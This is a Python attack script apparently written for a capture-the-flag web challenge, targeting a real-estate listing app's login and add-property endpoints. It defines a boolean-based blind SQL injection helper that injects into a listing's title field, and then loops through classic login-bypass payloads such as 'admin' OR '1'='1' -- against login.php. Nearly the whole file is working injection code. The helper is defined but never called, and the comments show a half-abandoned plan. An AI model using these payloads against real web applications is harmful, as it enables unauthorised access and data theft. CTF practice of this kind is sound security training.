#!/usr/bin/env python3
import requests
import re

# Base URL
base_url = "https://db908eef388d928f.chal.ctf.ae"

# Login first
session = requests.Session()
login_data = {
    "username": "guest",
    "password": "guest"
}
response = session.post(f"{base_url}/login.php", data=login_data, allow_redirects=True)
print("Logged in as guest")

# Try boolean-based blind SQL injection to extract flag character by character
# We can use the add_property endpoint and check if the property was created or not

def test_condition(condition):
    """Test a SQL condition by trying to add a property with it"""
    # If condition is true, property should be added successfully
    # If false, it might fail or behave differently

    # Payload that uses conditional logic
    # If condition is true, use 'TRUEVAL', else cause an error or use 'FALSEVAL'
    payload = f"test' OR {condition}) -- x"

    data = {
        "title": payload,
        "description": "test",
        "address": "test",
        "price": "1000",
        "property_type": "apartment",
        "bedrooms": "1",
        "bathrooms": "1",
        "area_sqft": "500",
        "amenities": "test",
        "contact_info": "test"
    }

    response = session.post(f"{base_url}/add-property.php", data=data, allow_redirects=True)

    # Check if property was added successfully
    if "success" in response.text.lower():
        return True
    return False

# Try to extract flag length first
print("\nAttempting to extract flag...")

# Actually, let's just try to login as admin with different approaches
# Maybe try SQL injection in username field
print("\nTrying to bypass login...")

# Try various SQL injection payloads in username
payloads = [
    ("admin' OR '1'='1", "x"),
    ("admin' OR '1'='1' -- ", "x"),
    ("admin' -- ", "x"),
    ("' OR 1=1 -- ", "x"),
]

for user, pwd in payloads:
    login_data = {"username": user, "password": pwd}
    response = session.post(f"{base_url}/login.php", data=login_data, allow_redirects=True)
    if "welcome" in response.text.lower() and "admin" in response.text.lower():
        print(f"SUCCESS! Logged in with: {user}")
        print(response.text[:500])
        break
else:
    print("Login bypass failed")

print("\nDone")
